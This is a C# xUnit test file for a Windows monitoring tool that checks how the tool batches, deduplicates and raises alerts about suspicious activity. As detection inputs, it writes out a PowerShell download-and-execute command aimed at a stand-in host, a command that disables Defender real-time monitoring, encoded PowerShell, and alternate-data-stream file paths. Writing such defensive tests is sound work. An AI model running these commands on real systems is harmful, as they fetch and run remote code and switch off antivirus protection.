using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Threading;
using System.Threading.Tasks;
using PcCheck.Checks;
using PcCheck.Model;
using PcCheck.Ui;
using PcCheck.Watch;
using Xunit;

namespace PcCheck.Tests
{
    /// <summary>Когда о замеченном говорят, когда молчат и что не должно потеряться.</summary>
    public sealed partial class WatchRuleTests
    {
        private readonly HashSet<string> _known = new HashSet<string>();
        private WatchNews _newsMaker;

        private WatchNews News => _newsMaker ?? (_newsMaker = new WatchNews(_known.Contains));

        private string Tell(EpisodeKind kind, string subject, string detail = "", bool severe = false, int seconds = 0) =>
            News.Add(new Episode { Kind = kind, Subject = subject, Detail = detail, Severe = severe, Unsigned = true, From = _now, To = _now }, _now = _now.AddSeconds(seconds));

        [Fact]
        public void Danger_and_strangers_do_not_wait_for_the_pause()
        {
            Assert.Contains("odd.exe", Tell(EpisodeKind.Stranger, @"C:\Users\Мария\AppData\Local\Temp\odd.exe", "8.8.4.4"));
            Assert.NotNull(Tell(EpisodeKind.Command, Hidden, "powershell -enc AAAA", true, 1));
            Assert.NotNull(Tell(EpisodeKind.RemoteSession, "Мария", "203.0.113.9", seconds: 1));
            Assert.NotNull(Tell(EpisodeKind.RemoteTool, @"C:\Program Files\AnyDesk\AnyDesk.exe", "AnyDesk", seconds: 1));
            Assert.NotNull(Tell(EpisodeKind.Incoming, Hidden, "3389 8.8.4.4", seconds: 1));
            Assert.NotNull(Tell(EpisodeKind.Added, "support", "Account\nWarning\n0\nsupport", seconds: 1));
            Assert.NotNull(Tell(EpisodeKind.Protection, "", seconds: 1));
        }

        [Fact]
        public void Warnings_close_together_come_in_one_message_and_none_is_lost()
        {
            Assert.NotNull(Tell(EpisodeKind.Stranger, @"C:\Temp\one.exe", "8.8.4.4"));
            Assert.Null(Tell(EpisodeKind.Stranger, @"C:\Temp\two.exe", "8.8.4.4", seconds: 10));
            Assert.Null(Tell(EpisodeKind.Stranger, @"C:\Temp\three.exe", "8.8.4.4", seconds: 10));
            Assert.Null(News.Due(_now.AddSeconds(30)));
            string both = News.Due(_now.AddMinutes(2));
            Assert.Contains("two.exe", both);
            Assert.Contains("three.exe", both);
            Assert.True(both.Length <= 250);
            Assert.Null(News.Due(_now.AddMinutes(9)));
        }

        [Fact]
        public void Waiting_warning_survives_a_clock_moved_back()
        {
            Assert.NotNull(Tell(EpisodeKind.Stranger, @"C:\Temp\one.exe", "8.8.4.4"));
            Assert.Null(Tell(EpisodeKind.Stranger, @"C:\Temp\two.exe", "8.8.4.4", seconds: 10));
            Assert.Contains("two.exe", News.Due(_now.AddHours(-3)));
        }

        [Fact]
        public void Same_thing_is_told_once_a_day_but_another_file_is_told_again()
        {
            Assert.NotNull(Tell(EpisodeKind.Command, Hidden, "powershell -enc AAAA", true));
            Assert.Null(Tell(EpisodeKind.Command, Hidden, "powershell -enc AAAA", true, 3600));
            Assert.NotNull(Tell(EpisodeKind.Command, Hidden, "powershell -enc AAAA\npowershell -enc BBBB", true, 1));
            Assert.NotNull(Tell(EpisodeKind.Command, @"C:\Temp\host.exe", "powershell -enc AAAA", true, 1));
            Assert.NotNull(Tell(EpisodeKind.Command, Hidden, "powershell -enc AAAA", true, 86400));
        }

        [Fact]
        public void Protection_switched_off_again_is_told_again()
        {
            Assert.NotNull(Tell(EpisodeKind.Protection, ""));
            Assert.NotNull(Tell(EpisodeKind.Protection, "", seconds: 1800));
        }

        [Fact]
        public void Known_file_silences_a_warning_but_not_a_danger()
        {
            _known.Add(Hidden);
            Assert.Null(Tell(EpisodeKind.Stranger, Hidden, "8.8.4.4"));
            Assert.Null(News.Due(_now.AddHours(1)));
            Assert.NotNull(Tell(EpisodeKind.Command, Hidden, "powershell -enc AAAA", true));
            Assert.Null(Tell(EpisodeKind.Load, Hidden, seconds: 600));
            string back = News.Add(new Episode { Kind = EpisodeKind.Load, Subject = Hidden, Unsigned = true, StoppedOnReturn = true, From = _now, To = _now }, _now);
            Assert.Contains("host.exe", back);
        }

        [Fact]
        public void Second_dangerous_command_of_the_same_program_is_told_too()
        {
            const string shell = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
            See(Here);
            _commands[100] = "powershell -w hidden -c iex (iwr http://203.0.113.9/a.ps1)";
            See(Here, Started(), shell);
            See(Here, Started(), shell);
            Assert.Single(_told);
            _commands[100] = "powershell -c Set-MpPreference -DisableRealtimeMonitoring $true";
            See(Here, Started(), shell);
            Assert.Equal(2, _told.Count);
            Assert.Same(_told[0], _told[1]);
            Assert.Contains("DisableRealtimeMonitoring", _told[1].Detail.Split('\n').Last());
        }

        [Theory]
        [InlineData("Get-ChildItem 'D:\\Проект' | Select-Object Name", "-NoProfile", false)]
        [InlineData("Get-ChildItem 'D:\\Проект' | Select-Object Name", "-w hidden", true)]
        [InlineData("& ([scriptblock]::Create($a + $b))", "-NoProfile", true)]
        [InlineData("cscript C:\\Users\\Public\\run.vbs", "-NoProfile", true)]
        [InlineData("iex (iwr http://203.0.113.9/a.ps1)", "-NoProfile", true)]
        [InlineData("Set-MpPreference -DisableRealtimeMonitoring $true", "-NoProfile", true)]
        public void Encoded_command_is_told_by_what_is_inside(string inside, string flags, bool told)
        {
            _commands[100] = "powershell.exe " + flags + " -EncodedCommand " + Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(inside));
            See(Here);
            See(Here, Started(), @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe");
            Assert.Equal(told ? 1 : 0, _told.Count);
            if (told) Assert.Contains(inside.Substring(0, 12), _told[0].Detail);
            Assert.Equal(told, _recorder.Day.Episodes.Count > 0);
        }

        [Fact]
        public void Long_command_without_spaces_is_read_in_time()
        {
            string body = new string('x', 3900);
            var clock = System.Diagnostics.Stopwatch.StartNew();
            Assert.Contains(body, Secrets.Hide("tool.exe " + body));
            Assert.True(clock.ElapsedMilliseconds < 1000, "разбор занял, мс: " + clock.ElapsedMilliseconds);
            Assert.DoesNotContain("Pa55", Secrets.Hide("$x = 'Pa55 word' | ConvertTo-SecureString -AsPlainText"));
            Assert.DoesNotContain("Pa55", Secrets.Hide("Pa55word | ConvertTo-SecureString -AsPlainText"));
        }

        [Fact]
        public void Program_started_before_midnight_is_still_a_stranger_after_it()
        {
            _files[Hidden] = Sample.Unsigned();
            _now = new DateTime(2026, 12, 21, 23, 59, 30);
            See(Here);
            See(Here, Started(), Hidden);
            _now = _now.AddMinutes(1);
            See(Here, OnlineTo("8.8.4.4", 443, false), Hidden);
            See(Here, OnlineTo("8.8.4.4", 443, false), Hidden);
            Assert.Equal(new[] { EpisodeKind.Stranger }, Alarms);
        }

        [Fact]
        public void Failed_look_is_reported_and_the_defender_log_is_read_again_from_the_same_place()
        {
            var ages = new List<TimeSpan>();
            bool broken = true;
            DateTime now = Sample.Now;
            var changes = new WatchChanges(now, age =>
            {
                ages.Add(age);
                Snapshot s = Sample.CleanPc();
                s.TakenAt = now;
                if (broken) s.Failed["defenderlog"] = "журнал занят";
                return Task.FromResult(s);
            });
            string Look()
            {
                now = now.AddMinutes(6);
                changes.Take(now, out _);
                string problem = null;
                Assert.True(SpinWait.SpinUntil(() => { changes.Take(now, out problem); return changes.IsIdle; }, 10000));
                return problem;
            }
            Assert.Equal("журнал занят", Look());
            broken = false;
            Assert.Null(Look());
            Assert.Null(Look());
            Assert.Equal(new[] { 7, 13, 7 }, ages.Select(a => (int)a.TotalMinutes));
        }

        [Theory]
        [InlineData("Disguise\t2026", "мусор")]
        [InlineData("Added\t2026", "Task")]
        public void Event_that_cannot_be_judged_spoils_the_day_and_not_the_window(string row, string detail)
        {
            var kind = (EpisodeKind)Enum.Parse(typeof(EpisodeKind), row.Split('\t')[0]);
            var day = new WatchDay { Date = _now.Date };
            string good = kind == EpisodeKind.Disguise ? nameof(Trait.FakeSystem) : "Task\nWarning\n0\nОбновление";
            day.Episodes.Add(new Episode { Kind = kind, Subject = Hidden, From = _now, To = _now, Detail = good });
            WatchStore.Save(day, _folder);
            Assert.False(WatchStore.LoadDay(_folder, _now).Unread);
            day.Episodes[0].Detail = detail;
            WatchStore.Save(day, _folder);
            WatchDay loaded = WatchStore.LoadDay(_folder, _now);
            Assert.True(loaded.Unread);
            Assert.Empty(loaded.Episodes);
        }

        [Theory]
        [InlineData(@"C:\Temp\letter.txt", @"C:\Temp\letter.txt")]
        [InlineData(@"C:\Temp\letter.txt:program.exe", @"C:\Temp\letter.txt")]
        [InlineData(@"\\?\C:\Temp\letter.txt:program.exe:$DATA", @"\\?\C:\Temp\letter.txt")]
        [InlineData(@"\\server\share\letter.txt", @"\\server\share\letter.txt")]
        [InlineData("C:", "C:")]
        public void Hidden_part_of_a_file_is_cut_from_its_path(string path, string file) => Assert.Equal(file, MainWindow.OnDisk(path));
    }
}
